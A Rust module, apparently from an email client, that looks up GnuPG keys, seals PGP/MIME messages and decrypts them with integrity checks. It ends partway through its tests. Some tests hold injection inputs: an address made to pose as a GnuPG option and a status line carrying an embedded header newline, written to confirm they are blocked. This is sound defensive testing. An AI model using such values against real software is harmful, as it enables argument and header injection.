//! OpenPGP through the user's own GnuPG: finding a recipient's encryption key
//! and sealing an outgoing message as PGP/MIME (RFC 3156).
//!
//! GnuPG runs as a bounded subprocess (`crate::process::run`): `--batch`, no
//! terminal, no key fetching from the network, the message on stdin and the
//! ciphertext on stdout. Only addresses and fingerprints reach argv; no
//! passphrase or secret key is ever needed to encrypt. Key listings are
//! untrusted input and parsed defensively.
//!
//! Decryption (`reader.decrypt`) is only ever asked for by the user. GnuPG's
//! agent asks for the passphrase in its own pinentry; noirMail never sees it.
//! The plaintext lives in memory only: it is rendered like any message and
//! never written to a cache. A message without integrity protection, or one
//! whose encrypted part sits beside other parts, is refused rather than
//! shown (EFAIL).

use serde_json::{Value, json};
use std::time::Duration;

type Result<T> = std::result::Result<T, &'static str>;

const GPG: &str = "gpg";
const LIST_LIMIT: usize = 4 * 1024 * 1024;
const MAX_LOOKUPS: usize = 100;

#[cfg(test)]
thread_local! {
    /// Tests point GnuPG at a throwaway keyring instead of the user's.
    static TEST_HOME: std::cell::RefCell<Option<std::path::PathBuf>> = const { std::cell::RefCell::new(None) };
}

fn base_args() -> Vec<String> {
    #[allow(unused_mut)]
    let mut args: Vec<String> = [
        "--batch",
        "--no-tty",
        "--quiet",
        "--no-greeting",
        "--no-auto-key-retrieve",
        "--no-auto-key-locate",
        "--with-colons",
        "--fixed-list-mode",
    ]
    .iter()
    .map(|s| (*s).to_owned())
    .collect();
    #[cfg(test)]
    TEST_HOME.with(|home| {
        if let Some(home) = &*home.borrow() {
            args.splice(0..0, ["--homedir".to_owned(), home.display().to_string()]);
        }
    });
    args
}

/// The argv for finding `email`'s key: the address only ever after `--`
/// and inside `<…>`, so it is a search pattern, never an option.
fn lookup_args(email: &str) -> Vec<String> {
    let mut args = base_args();
    args.extend(["--list-keys".into(), "--".into(), format!("<{email}>")]);
    args
}

/// A key that can encrypt to one address.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Key {
    pub fingerprint: String,
    pub user_id: String,
    /// GnuPG's validity: true when the key is fully or ultimately valid
    /// (signed into the user's web of trust), false when merely present.
    pub verified: bool,
}

fn plain_address(email: &str) -> Option<String> {
    let email = email.trim().to_ascii_lowercase();
    let (local, domain) = email.split_once('@')?;
    let ok = !local.is_empty()
        && domain.contains('.')
        && email.len() <= 254
        && email
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"!#$%&'*+-/=?^_`{|}~.@".contains(&b));
    ok.then_some(email)
}

/// The best key in `--with-colons` output whose user ID names `email` exactly.
pub(crate) fn parse_listing(listing: &str, email: &str) -> Option<Key> {
    let wanted = format!("<{email}>");
    let mut best: Option<Key> = None;
    let mut current: Option<(bool, bool, Option<String>, Option<String>)> = None;
    // (usable, verified, fingerprint, matching uid)
    let finish = |entry: Option<(bool, bool, Option<String>, Option<String>)>,
                      best: &mut Option<Key>| {
        if let Some((true, verified, Some(fingerprint), Some(user_id))) = entry {
            let better = match best {
                None => true,
                Some(b) => verified && !b.verified,
            };
            if better {
                *best = Some(Key { fingerprint, user_id, verified });
            }
        }
    };
    for line in listing.lines() {
        let fields: Vec<&str> = line.split(':').collect();
        match fields.first().copied() {
            Some("pub") => {
                finish(current.take(), &mut best);
                let validity = fields.get(1).copied().unwrap_or("");
                let capabilities = fields.get(11).copied().unwrap_or("");
                // Revoked, expired, invalid or disabled keys never encrypt.
                let usable = !matches!(validity, "r" | "e" | "i" | "d" | "n")
                    && capabilities.contains('E')
                    && !capabilities.contains('D');
                current = Some((usable, matches!(validity, "f" | "u"), None, None));
            }
            Some("fpr") => {
                if let Some(entry) = current.as_mut()
                    && entry.2.is_none()
                {
                    let fpr = fields.get(9).copied().unwrap_or("");
                    if (fpr.len() == 40 || fpr.len() == 64)
                        && fpr.bytes().all(|b| b.is_ascii_hexdigit())
                    {
                        entry.2 = Some(fpr.to_ascii_uppercase());
                    }
                }
            }
            Some("uid") => {
                let validity = fields.get(1).copied().unwrap_or("");
                let uid = unescape(fields.get(9).copied().unwrap_or(""));
                if let Some(entry) = current.as_mut()
                    && entry.3.is_none()
                    && !matches!(validity, "r" | "e" | "i")
                    && uid.to_ascii_lowercase().contains(&wanted)
                {
                    entry.3 = Some(uid.chars().filter(|c| !c.is_control()).take(256).collect());
                }
            }
            _ => {}
        }
    }
    finish(current.take(), &mut best);
    best
}

/// GnuPG escapes `:` and control bytes in colon listings as `\xNN`.
fn unescape(value: &str) -> String {
    let mut out = Vec::with_capacity(value.len());
    let bytes = value.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'\\'
            && i + 3 < bytes.len()
            && bytes[i + 1] == b'x'
            && let Ok(byte) = u8::from_str_radix(&value[i + 2..i + 4], 16)
        {
            out.push(byte);
            i += 4;
            continue;
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// The encryption key for one address in the user's keyring, if any.
pub fn lookup(email: &str) -> Result<Option<Key>> {
    let Some(email) = plain_address(email) else {
        return Ok(None);
    };
    let args = lookup_args(&email);
    match crate::process::run(GPG, &args, b"", Duration::from_secs(10), LIST_LIMIT) {
        Ok(output) => Ok(parse_listing(&String::from_utf8_lossy(&output), &email)),
        // gpg exits non-zero when nothing matches.
        Err("process_unavailable") => Err("pgp_unavailable"),
        Err(_) => Ok(None),
    }
}

/// `pgp.lookup {emails}` → `{available, keys: [{email, found, fingerprint, userId, verified}]}`.
pub fn rpc_lookup(params: &Value) -> Result<Value> {
    let object = params.as_object().ok_or("invalid_params")?;
    if object.keys().any(|k| k != "emails") {
        return Err("invalid_params");
    }
    let emails = object
        .get("emails")
        .and_then(Value::as_array)
        .ok_or("invalid_params")?;
    if emails.len() > MAX_LOOKUPS {
        return Err("invalid_params");
    }
    let mut keys = Vec::new();
    for email in emails {
        let email = email.as_str().ok_or("invalid_params")?;
        match lookup(email) {
            Ok(Some(key)) => keys.push(json!({"email": email, "found": true,
                "fingerprint": key.fingerprint, "userId": key.user_id, "verified": key.verified})),
            Ok(None) => keys.push(json!({"email": email, "found": false})),
            Err(error) => return Ok(json!({"available": false, "error": error, "keys": []})),
        }
    }
    Ok(json!({"available": true, "keys": keys}))
}

/// Encrypts `input` to `recipients` (visible key IDs) and `hidden` (Bcc:
/// key IDs withheld), ASCII-armoured.
fn encrypt(input: &[u8], recipients: &[String], hidden: &[String]) -> Result<Vec<u8>> {
    let mut args = base_args();
    args.retain(|a| a != "--with-colons" && a != "--fixed-list-mode");
    // The fingerprints were chosen by the user from their own keyring.
    args.extend(["--trust-model".into(), "always".into(), "--armor".into()]);
    for fingerprint in recipients {
        args.extend(["--recipient".into(), fingerprint.clone()]);
    }
    for fingerprint in hidden {
        args.extend(["--hidden-recipient".into(), fingerprint.clone()]);
    }
    args.extend(["--encrypt".into(), "--output".into(), "-".into()]);
    crate::process::run(
        GPG,
        &args,
        input,
        Duration::from_secs(60),
        crate::message::MAX_MESSAGE * 2,
    )
    .map_err(|error| if error == "process_unavailable" { "pgp_unavailable" } else { "pgp_encrypt_failed" })
}

/// Splits a raw message into its header lines (unfolded logical headers with
/// their original bytes) and body.
fn split(raw: &[u8]) -> Result<(Vec<Vec<u8>>, &[u8])> {
    let end = raw
        .windows(4)
        .position(|w| w == b"\r\n\r\n")
        .ok_or("invalid_message")?;
    let head = &raw[..end + 2];
    let body = &raw[end + 4..];
    let mut headers: Vec<Vec<u8>> = Vec::new();
    for line in head.split_inclusive(|b| *b == b'\n') {
        if line.first().is_some_and(|b| *b == b' ' || *b == b'\t') {
            headers.last_mut().ok_or("invalid_message")?.extend_from_slice(line);
        } else if !line.is_empty() {
            headers.push(line.to_vec());
        }
    }
    Ok((headers, body))
}

fn header_name(header: &[u8]) -> String {
    let colon = header.iter().position(|b| *b == b':').unwrap_or(0);
    String::from_utf8_lossy(&header[..colon]).trim().to_ascii_lowercase()
}

/// Rewrites a composed message as `multipart/encrypted`: the envelope headers
/// stay outside, the content (its `Content-*` headers and body) goes inside
/// the ciphertext. The Subject stays visible, as most clients expect.
pub fn seal(raw: &[u8], boundary: &str, recipients: &[String], hidden: &[String]) -> Result<Vec<u8>> {
    if recipients.is_empty() && hidden.is_empty() {
        return Err("pgp_no_recipients");
    }
    if boundary.is_empty() || !boundary.bytes().all(|b| b.is_ascii_alphanumeric() || b"=_-.".contains(&b)) {
        return Err("invalid_params");
    }
    let (headers, body) = split(raw)?;
    let mut outer = Vec::new();
    let mut inner = Vec::new();
    for header in headers {
        let name = header_name(&header);
        if name.starts_with("content-") {
            inner.extend_from_slice(&header);
        } else if name != "mime-version" {
            outer.extend_from_slice(&header);
        }
    }
    if inner.is_empty() {
        inner.extend_from_slice(b"Content-Type: text/plain; charset=utf-8\r\n");
    }
    inner.extend_from_slice(b"\r\n");
    inner.extend_from_slice(body);
    let armored = encrypt(&inner, recipients, hidden)?;
    let armored = String::from_utf8(armored).map_err(|_| "pgp_encrypt_failed")?;
    if !armored.starts_with("-----BEGIN PGP MESSAGE-----") || armored.contains(boundary) {
        return Err("pgp_encrypt_failed");
    }
    let armored = armored.replace("\r\n", "\n").replace('\n', "\r\n");
    let mut out = outer;
    out.extend_from_slice(b"MIME-Version: 1.0\r\n");
    out.extend_from_slice(
        format!(
            "Content-Type: multipart/encrypted; protocol=\"application/pgp-encrypted\";\r\n boundary=\"{boundary}\"\r\n\r\n"
        )
        .as_bytes(),
    );
    out.extend_from_slice(b"This is an OpenPGP/MIME encrypted message (RFC 4880 and 3156)\r\n");
    out.extend_from_slice(
        format!(
            "--{boundary}\r\nContent-Type: application/pgp-encrypted\r\nContent-Description: PGP/MIME version identification\r\n\r\nVersion: 1\r\n\r\n\
             --{boundary}\r\nContent-Type: application/octet-stream; name=\"encrypted.asc\"\r\nContent-Description: OpenPGP encrypted message\r\nContent-Disposition: inline; filename=\"encrypted.asc\"\r\n\r\n"
        )
        .as_bytes(),
    );
    out.extend_from_slice(armored.as_bytes());
    if !armored.ends_with("\r\n") {
        out.extend_from_slice(b"\r\n");
    }
    out.extend_from_slice(format!("--{boundary}--\r\n").as_bytes());
    Ok(out)
}

// ----- reading encrypted mail ------------------------------------------------

/// How a message is encrypted.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Sealed {
    /// PGP/MIME (RFC 3156): the whole message is `multipart/encrypted`.
    Mime,
    /// One text part that is an ASCII-armoured PGP message.
    Inline,
}

impl Sealed {
    pub(crate) fn name(self) -> &'static str {
        match self {
            Sealed::Mime => "pgp/mime",
            Sealed::Inline => "pgp/inline",
        }
    }
}

const BEGIN: &str = "-----BEGIN PGP MESSAGE-----";
const END: &str = "-----END PGP MESSAGE-----";
/// The user has this long to answer the pinentry.
const DECRYPT_TIMEOUT: Duration = Duration::from_secs(300);

fn essence(part: &Value) -> String {
    part["mimeType"].as_str().unwrap_or("").split(';').next().unwrap_or("").trim().to_ascii_lowercase()
}

fn header_value<'a>(part: &'a Value, name: &str) -> Option<&'a str> {
    part["headers"]
        .as_array()?
        .iter()
        .find(|h| h["name"].as_str().is_some_and(|n| n.eq_ignore_ascii_case(name)))
        .and_then(|h| h["value"].as_str())
}

/// A part's bytes when the resource carries them (not only a locator).
fn part_bytes(part: &Value) -> Option<Vec<u8>> {
    let data = part["body"]["data"].as_str().filter(|d| !d.is_empty())?;
    if data.len() > crate::message::MAX_MESSAGE * 4 / 3 + 4 {
        return None;
    }
    base64::Engine::decode(&base64::engine::general_purpose::URL_SAFE_NO_PAD, data.trim_end_matches('=')).ok()
}

/// The armoured block of an inline-encrypted text: exactly one, on its own
/// lines. Anything before or after it is not part of the secret and is
/// dropped, never shown beside the plaintext.
fn armored_block(text: &[u8]) -> Option<&[u8]> {
    let text = std::str::from_utf8(text).ok()?;
    let start = text.find(BEGIN)?;
    let end = text[start..].find(END)? + start + END.len();
    if text[end..].contains(BEGIN) || (start > 0 && !text[..start].ends_with('\n')) {
        return None;
    }
    Some(&text.as_bytes()[start..end])
}

/// Whether (and how) a message resource is encrypted.
pub(crate) fn sealed_kind(resource: &Value) -> Option<Sealed> {
    let payload = &resource["payload"];
    match essence(payload).as_str() {
        "multipart/encrypted" => header_value(payload, "Content-Type")
            .is_some_and(|v| v.to_ascii_lowercase().contains("application/pgp-encrypted"))
            .then_some(Sealed::Mime),
        "text/plain" => part_bytes(payload).and_then(|b| armored_block(&b).map(|_| Sealed::Inline)),
        _ => None,
    }
}

/// The ciphertext to hand GnuPG.
fn ciphertext(resource: &Value, kind: Sealed) -> Result<Vec<u8>> {
    let payload = &resource["payload"];
    match kind {
        Sealed::Mime => {
            let parts = payload["parts"].as_array().ok_or("pgp_invalid_message")?;
            // RFC 3156: the version part, then the encrypted data. Nothing else.
            if parts.len() != 2 || essence(&parts[0]) != "application/pgp-encrypted" {
                return Err("pgp_invalid_message");
            }
            part_bytes(&parts[1]).ok_or("pgp_part_unavailable")
        }
        Sealed::Inline => {
            let bytes = part_bytes(payload).ok_or("pgp_part_unavailable")?;
            armored_block(&bytes).map(<[u8]>::to_vec).ok_or("pgp_invalid_message")
        }
    }
}

/// `%XX`-escaped status text (GnuPG escapes control characters) as one
/// clean line.
fn status_text(value: &str) -> String {
    let bytes = value.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let Ok(b) = u8::from_str_radix(&value[i + 1..i + 3], 16)
        {
            out.push(b);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out)
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .chars()
        .take(300)
        .collect()
}

/// What GnuPG's status lines say about one decryption.
#[derive(Debug, Default, PartialEq)]
pub(crate) struct Outcome {
    pub decrypted: bool,
    pub integrity: bool,
    pub no_secret_key: bool,
    /// `good`, `bad`, `unknownKey`, `expired`, `revoked` or `none`.
    pub signature: &'static str,
    pub signer: String,
    pub fingerprint: String,
    pub trusted: bool,
}

/// Reads `[GNUPG:]` status lines; every other line is ignored.
pub(crate) fn parse_status(status: &str) -> Outcome {
    let mut o = Outcome { signature: "none", ..Outcome::default() };
    let mut failed = false;
    for line in status.lines() {
        let Some(rest) = line.strip_prefix("[GNUPG:] ") else { continue };
        let mut words = rest.splitn(3, ' ');
        let keyword = words.next().unwrap_or("");
        let first = words.next().unwrap_or("");
        let rest = words.next().unwrap_or("");
        match keyword {
            "DECRYPTION_OKAY" => o.decrypted = true,
            "DECRYPTION_FAILED" | "BADMDC" => failed = true,
            "GOODMDC" => o.integrity = true,
            // DECRYPTION_INFO <mdc> <sym> [<aead>]: AEAD protects integrity too.
            "DECRYPTION_INFO" => {
                if rest.split_whitespace().nth(1).is_some_and(|aead| aead != "0") {
                    o.integrity = true;
                }
            }
            "NO_SECKEY" => o.no_secret_key = true,
            "GOODSIG" => {
                o.signature = "good";
                o.signer = status_text(rest);
            }
            "EXPSIG" | "EXPKEYSIG" => {
                o.signature = "expired";
                o.signer = status_text(rest);
            }
            "REVKEYSIG" => {
                o.signature = "revoked";
                o.signer = status_text(rest);
            }
            "BADSIG" => {
                o.signature = "bad";
                o.signer = status_text(rest);
            }
            "ERRSIG" if o.signature == "none" => o.signature = "unknownKey",
            "VALIDSIG" => o.fingerprint = first.chars().filter(char::is_ascii_hexdigit).take(64).collect(),
            "TRUST_FULLY" | "TRUST_ULTIMATE" => o.trusted = true,
            _ => {}
        }
    }
    if failed {
        o.decrypted = false;
    }
    o
}

/// Decrypts with the user's keyring. The agent may show its pinentry.
async fn decrypt(ciphertext: &[u8]) -> Result<(Vec<u8>, Outcome)> {
    let mut args = base_args();
    args.retain(|a| a != "--with-colons" && a != "--fixed-list-mode");
    args.extend(["--status-fd".into(), "2".into(), "--decrypt".into()]);
    let output = crate::process::async_run::run(GPG, &args, ciphertext, DECRYPT_TIMEOUT, crate::message::MAX_MESSAGE)
        .await
        .map_err(|error| if error == "process_unavailable" { "pgp_unavailable" } else { "pgp_decrypt_failed" })?;
    let outcome = parse_status(&String::from_utf8_lossy(&output.stderr));
    if outcome.no_secret_key && !outcome.decrypted {
        return Err("pgp_no_secret_key");
    }
    if !outcome.decrypted || output.stdout.is_empty() {
        return Err("pgp_decrypt_failed");
    }
    if !outcome.integrity {
        return Err("pgp_not_integrity_protected");
    }
    Ok((output.stdout, outcome))
}

/// The message as it reads once decrypted: its own envelope headers over
/// the decrypted entity (PGP/MIME) or text (inline).
fn opened(resource: &Value, kind: Sealed, plain: &[u8]) -> Result<Value> {
    let mut entity = match kind {
        Sealed::Mime => plain.to_vec(),
        Sealed::Inline => {
            let mut raw = b"Content-Type: text/plain; charset=utf-8\r\n\r\n".to_vec();
            raw.extend_from_slice(plain);
            raw
        }
    };
    // A decrypted entity with no header block at all is plain text.
    if kind == Sealed::Mime && !entity.windows(2).any(|w| w == b"\n\n") && !entity.windows(4).any(|w| w == b"\r\n\r\n") {
        let mut raw = b"Content-Type: text/plain; charset=utf-8\r\n\r\n".to_vec();
        raw.append(&mut entity);
        entity = raw;
    }
    let mut payload = crate::message::parse(&entity).map_err(|_| "pgp_invalid_message")?;
    let outer: Vec<Value> = resource["payload"]["headers"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|h| {
            let name = h["name"].as_str().unwrap_or("").to_ascii_lowercase();
            !name.starts_with("content-") && name != "mime-version"
        })
        .cloned()
        .collect();
    let inner: Vec<Value> = payload["headers"]
        .as_array()
        .into_iter()
        .flatten()
        .filter(|h| h["name"].as_str().unwrap_or("").to_ascii_lowercase().starts_with("content-"))
        .cloned()
        .collect();
    payload["headers"] = Value::Array(outer.into_iter().chain(inner).collect());
    let mut out = json!({"id": resource["id"], "threadId": resource["threadId"], "labelIds": resource["labelIds"],
        "internalDate": resource["internalDate"], "sizeEstimate": resource["sizeEstimate"], "snippet": "", "payload": payload});
    if out["labelIds"].is_null() {
        out["labelIds"] = json!([]);
    }
    Ok(out)
}

/// Decrypts a message resource: the readable resource (memory only) and
/// what the signature says, for `reader.decrypt`.
pub(crate) async fn open_sealed(resource: &Value) -> Result<(Value, Value)> {
    let kind = sealed_kind(resource).ok_or("pgp_not_encrypted")?;
    let ciphertext = ciphertext(resource, kind)?;
    let (plain, outcome) = decrypt(&ciphertext).await?;
    let opened = opened(resource, kind, &plain)?;
    let info = json!({"kind": kind.name(), "signature": outcome.signature, "signer": outcome.signer,
                      "fingerprint": outcome.fingerprint, "trusted": outcome.trusted});
    Ok((opened, info))
}

#[cfg(test)]
mod tests {
    use super::*;

    const LISTING: &str = "tru::1:1700000000:0:3:1:5\n\
pub:-:255:22:AAAAAAAAAAAAAAAA:1700000000:::-:::scESC::::::23::0:\n\
fpr:::::::::0123456789ABCDEF0123456789ABCDEF01234567:\n\
uid:-::::1700000000::HASH::Jane Example <jane@example.org>::::::::::0:\n\
sub:-:255:18:BBBBBBBBBBBBBBBB:1700000000::::::e::::::23:\n\
pub:r:255:22:CCCCCCCCCCCCCCCC:1700000000:::-:::scESC::::::23::0:\n\
fpr:::::::::FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF:\n\
uid:r::::1700000000::HASH::Jane Example <jane@example.org>::::::::::0:\n";

    #[test]
    fn picks_the_usable_key_for_the_exact_address() {
        let key = parse_listing(LISTING, "jane@example.org").unwrap();
        assert_eq!(key.fingerprint, "0123456789ABCDEF0123456789ABCDEF01234567");
        assert!(!key.verified);
        assert_eq!(parse_listing(LISTING, "ane@example.org"), None, "no substring matches");
    }

    #[test]
    fn revoked_and_signing_only_keys_never_encrypt() {
        let revoked = LISTING.replace("pub:-:", "pub:r:");
        assert_eq!(parse_listing(&revoked, "jane@example.org"), None);
        let signing = LISTING.replace("scESC", "scSC");
        assert_eq!(parse_listing(&signing, "jane@example.org"), None);
    }

    #[test]
    fn an_address_never_becomes_a_gpg_option() {
        // `-` is legal in an address, so one can look like an option; it
        // must reach GnuPG only after `--`, wrapped in <>.
        let email = plain_address("--homedir=/tmp@x.org").unwrap();
        let args = lookup_args(&email);
        let end = args.iter().position(|a| a == "--").expect("options end");
        assert_eq!(&args[end + 1..], ["<--homedir=/tmp@x.org>"]);
        assert!(!args[..end].iter().any(|a| a.contains("/tmp@x.org")));
        assert!(args.contains(&"--no-auto-key-retrieve".to_owned()), "no network key fetch");
        for bad in ["not an address", "a b@example.org", "a@b", "a@example.org\n--x", "<a@example.org>"] {
            assert_eq!(plain_address(bad), None, "{bad:?}");
        }
    }

    #[test]
    fn seal_keeps_the_envelope_outside() {
        let raw = b"From: a@example.org\r\nTo: b@example.org\r\nSubject: Hi\r\nMIME-Version: 1.0\r\nContent-Type: text/plain;\r\n charset=utf-8\r\n\r\nsecret body\r\n";
        let (headers, body) = split(raw).unwrap();
        assert_eq!(headers.len(), 5);
        assert_eq!(header_name(&headers[4]), "content-type");
        assert!(headers[4].ends_with(b"charset=utf-8\r\n"));
        assert_eq!(body, b"secret body\r\n");
        assert_eq!(seal(raw, "x", &[], &[]), Err("pgp_no_recipients"));
        assert_eq!(seal(raw, "a\"b", &["F".into()], &[]), Err("invalid_params"));
    }
}

/// A throwaway GnuPG keyring for one test thread, with synthetic keys. It
/// never touches the user's own keyring; dropping it stops its agent and
/// deletes it.
#[cfg(test)]
pub(crate) mod testing {
    use std::path::PathBuf;
    use std::time::Duration;

    pub struct Keyring {
        home: PathBuf,
    }

    impl Keyring {
        /// `None` when GnuPG is not installed (the caller reports the skip).
        pub fn new() -> Option<Self> {
            if std::process::Command::new(super::GPG).arg("--version").output().is_err() {
                return None;
            }
            let home = std::env::temp_dir().join(format!(
                "noirmail-gpg-{}-{}",
                std::process::id(),
                std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos()
            ));
            #[cfg(unix)]
            {
                use std::os::unix::fs::DirBuilderExt;
                std::fs::DirBuilder::new().mode(0o700).create(&home).unwrap();
            }
            #[cfg(not(unix))]
            std::fs::create_dir(&home).unwrap();
            super::TEST_HOME.with(|h| *h.borrow_mut() = Some(home.clone()));
            Some(Self { home })
        }

        /// An encryption-capable key for `email`, with no passphrase.
        pub fn generate(&self, email: &str) {
            let args: Vec<String> = [
                "--homedir", &self.home.display().to_string(), "--batch", "--quiet",
                "--pinentry-mode", "loopback", "--passphrase", "",
                // future-default: an ed25519 primary key and a cv25519
                // encryption subkey.
                "--quick-gen-key", &format!("Synthetic <{email}>"), "future-default", "default", "never",
            ]
            .iter()
            .map(|s| s.to_string())
            .collect();
            crate::process::run(super::GPG, &args, b"", Duration::from_secs(60), 1 << 20)
                .expect("synthetic key");
            assert!(super::lookup(email).unwrap().is_some(), "the synthetic key encrypts");
        }

        /// The packet listing of `message`. GnuPG exits non-zero when it
        /// meets an anonymous recipient, so the status is not checked.
        pub fn packets(&self, message: &[u8]) -> String {
            use std::io::Write;
            let mut child = std::process::Command::new(super::GPG)
                .args(["--homedir", &self.home.display().to_string(), "--batch", "--quiet", "--list-packets",
                       "--pinentry-mode", "loopback", "--passphrase", ""])
                .stdin(std::process::Stdio::piped())
                .stdout(std::process::Stdio::piped())
                .stderr(std::process::Stdio::piped())
                .spawn()
                .unwrap();
            child.stdin.take().unwrap().write_all(message).unwrap();
            let out = child.wait_with_output().unwrap();
            String::from_utf8_lossy(&out.stdout).into_owned() + &String::from_utf8_lossy(&out.stderr)
        }

        pub fn run(&self, args: &[&str], input: &[u8]) -> Vec<u8> {
            let mut all = vec!["--homedir".to_owned(), self.home.display().to_string(), "--batch".into(), "--quiet".into()];
            all.extend(args.iter().map(|s| s.to_string()));
            crate::process::run(super::GPG, &all, input, Duration::from_secs(60), 1 << 22).expect("gpg")
        }
    }

    impl Drop for Keyring {
        fn drop(&mut self) {
            super::TEST_HOME.with(|h| *h.borrow_mut() = None);
            let _ = std::process::Command::new("gpgconf")
                .args(["--homedir", &self.home.display().to_string(), "--kill", "all"])
                .output();
            let _ = std::fs::remove_dir_all(&self.home);
        }
    }
}

#[cfg(test)]
mod round_trip {
    use super::testing::Keyring;
    use super::*;

    const RAW: &[u8] = b"From: synthetic@example.invalid\r\nTo: synthetic@example.invalid\r\nSubject: Visible\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Transfer-Encoding: 8bit\r\n\r\nGizli g\xc3\xb6vde\r\n";

    #[test]
    fn sealed_message_decrypts_to_the_original_content() {
        let Some(keyring) = Keyring::new() else {
            eprintln!("SKIPPED: GnuPG is not installed");
            return;
        };
        keyring.generate("synthetic@example.invalid");
        let key = lookup("synthetic@example.invalid").unwrap().expect("synthetic key");
        let sealed = seal(RAW, "=_test_pgp", &[key.fingerprint], &[]).unwrap();
        let text = String::from_utf8(sealed).unwrap();
        assert!(text.contains("Subject: Visible\r\n"));
        assert!(text.contains("multipart/encrypted; protocol=\"application/pgp-encrypted\""));
        assert!(text.contains("Version: 1\r\n"));
        assert!(!text.contains("Gizli") && !text.contains("text/plain"), "content never leaves in clear");
        assert!(!text.contains("Content-Transfer-Encoding: 8bit"), "content headers are sealed too");
        let start = text.find("-----BEGIN PGP MESSAGE-----").unwrap();
        let end = text.find("-----END PGP MESSAGE-----").unwrap() + 25;
        let plain = keyring.run(&["--decrypt"], &text.as_bytes()[start..end]);
        let plain = String::from_utf8(plain).unwrap().replace("\r\n", "\n");
        assert!(plain.starts_with("Content-Type: text/plain; charset=utf-8\n"));
        assert!(plain.ends_with("\n\nGizli gövde\n"));
    }

    #[test]
    fn a_bcc_key_is_not_named_in_the_message() {
        let Some(keyring) = Keyring::new() else {
            eprintln!("SKIPPED: GnuPG is not installed");
            return;
        };
        keyring.generate("seen@example.invalid");
        keyring.generate("hidden@example.invalid");
        let seen = lookup("seen@example.invalid").unwrap().unwrap().fingerprint;
        let hidden = lookup("hidden@example.invalid").unwrap().unwrap().fingerprint;
        let sealed = String::from_utf8(seal(RAW, "=_test_bcc", std::slice::from_ref(&seen), std::slice::from_ref(&hidden)).unwrap()).unwrap();
        let start = sealed.find("-----BEGIN PGP MESSAGE-----").unwrap();
        let end = sealed.find("-----END PGP MESSAGE-----").unwrap() + 25;
        let packets = keyring.packets(&sealed.as_bytes()[start..end]);
        let key_ids: Vec<&str> = packets
            .lines()
            .filter(|l| l.starts_with(":pubkey enc packet:"))
            .filter_map(|l| l.split("keyid ").nth(1))
            .map(|rest| rest.split_whitespace().next().unwrap_or(""))
            .collect();
        assert_eq!(key_ids.len(), 2, "one session key per recipient: {packets}");
        assert!(key_ids.contains(&"0000000000000000"), "the Bcc recipient is anonymous");
        let hidden_subkeys = String::from_utf8_lossy(&keyring.run(&["--with-colons", "--list-keys", &hidden], b"")).into_owned();
        for id in key_ids.iter().filter(|id| **id != "0000000000000000") {
            assert!(!hidden_subkeys.contains(id), "the visible id is not the Bcc key's");
        }
    }

    #[test]
    fn a_missing_key_refuses_to_encrypt() {
        let Some(keyring) = Keyring::new() else {
            eprintln!("SKIPPED: GnuPG is not installed");
            return;
        };
        keyring.generate("known@example.invalid");
        assert!(lookup("known@example.invalid").unwrap().is_some());
        assert_eq!(lookup("unknown@example.invalid"), Ok(None));
        assert_eq!(lookup("KNOWN@example.invalid").unwrap().map(|k| k.user_id), Some("Synthetic <known@example.invalid>".into()));
        let rpc = rpc_lookup(&json!({"emails": ["known@example.invalid", "unknown@example.invalid"]})).unwrap();
        assert_eq!(rpc["available"], true);
        assert_eq!(rpc["keys"][0]["found"], true);
        assert_eq!(rpc["keys"][1]["found"], false);
        assert!(rpc_lookup(&json!({"emails": [], "extra": 1})).is_err());
        drop(keyring);
    }
}

#[cfg(test)]
mod reading {
    use super::testing::Keyring;
    use super::*;

    const RAW: &[u8] = b"From: friend@example.invalid\r\nTo: me@example.invalid\r\nSubject: Visible\r\nDate: Mon, 14 Dec 2026 10:00:00 +0000\r\nMIME-Version: 1.0\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Gizli <b>g\xc3\xb6vde</b></p>\r\n";

    fn resource(raw: &[u8]) -> Value {
        json!({"id": "m1", "threadId": "m1", "labelIds": ["INBOX"], "payload": crate::message::parse(raw).unwrap()})
    }

    fn text_resource(text: &str) -> Value {
        resource(format!("From: friend@example.invalid\r\nSubject: Inline\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n{text}").as_bytes())
    }

    #[test]
    fn only_integrity_protected_decryptions_count() {
        let ok = parse_status("[GNUPG:] DECRYPTION_INFO 2 9 0\n[GNUPG:] DECRYPTION_OKAY\n[GNUPG:] GOODMDC\n");
        assert!(ok.decrypted && ok.integrity);
        let aead = parse_status("[GNUPG:] DECRYPTION_INFO 0 9 2\n[GNUPG:] DECRYPTION_OKAY\n");
        assert!(aead.decrypted && aead.integrity, "AEAD carries its own integrity");
        let bare = parse_status("[GNUPG:] DECRYPTION_INFO 0 9 0\n[GNUPG:] DECRYPTION_OKAY\n");
        assert!(bare.decrypted && !bare.integrity, "no MDC: refused by decrypt()");
        let failed = parse_status("[GNUPG:] DECRYPTION_OKAY\n[GNUPG:] GOODMDC\n[GNUPG:] BADMDC\n");
        assert!(!failed.decrypted, "a later failure wins");
        // Only status lines count: human text cannot pose as one.
        let spoof = parse_status("gpg: [GNUPG:] DECRYPTION_OKAY\n  [GNUPG:] GOODMDC\n");
        assert_eq!(spoof, Outcome { signature: "none", ..Outcome::default() });
    }

    #[test]
    fn signature_states_and_signer_text_are_clean() {
        let o = parse_status("[GNUPG:] GOODSIG AAAA Ada %0ABcc: x <ada@example.invalid>\n[GNUPG:] VALIDSIG ABCDEF0123 2026\n[GNUPG:] TRUST_FULLY 0 pgp\n");
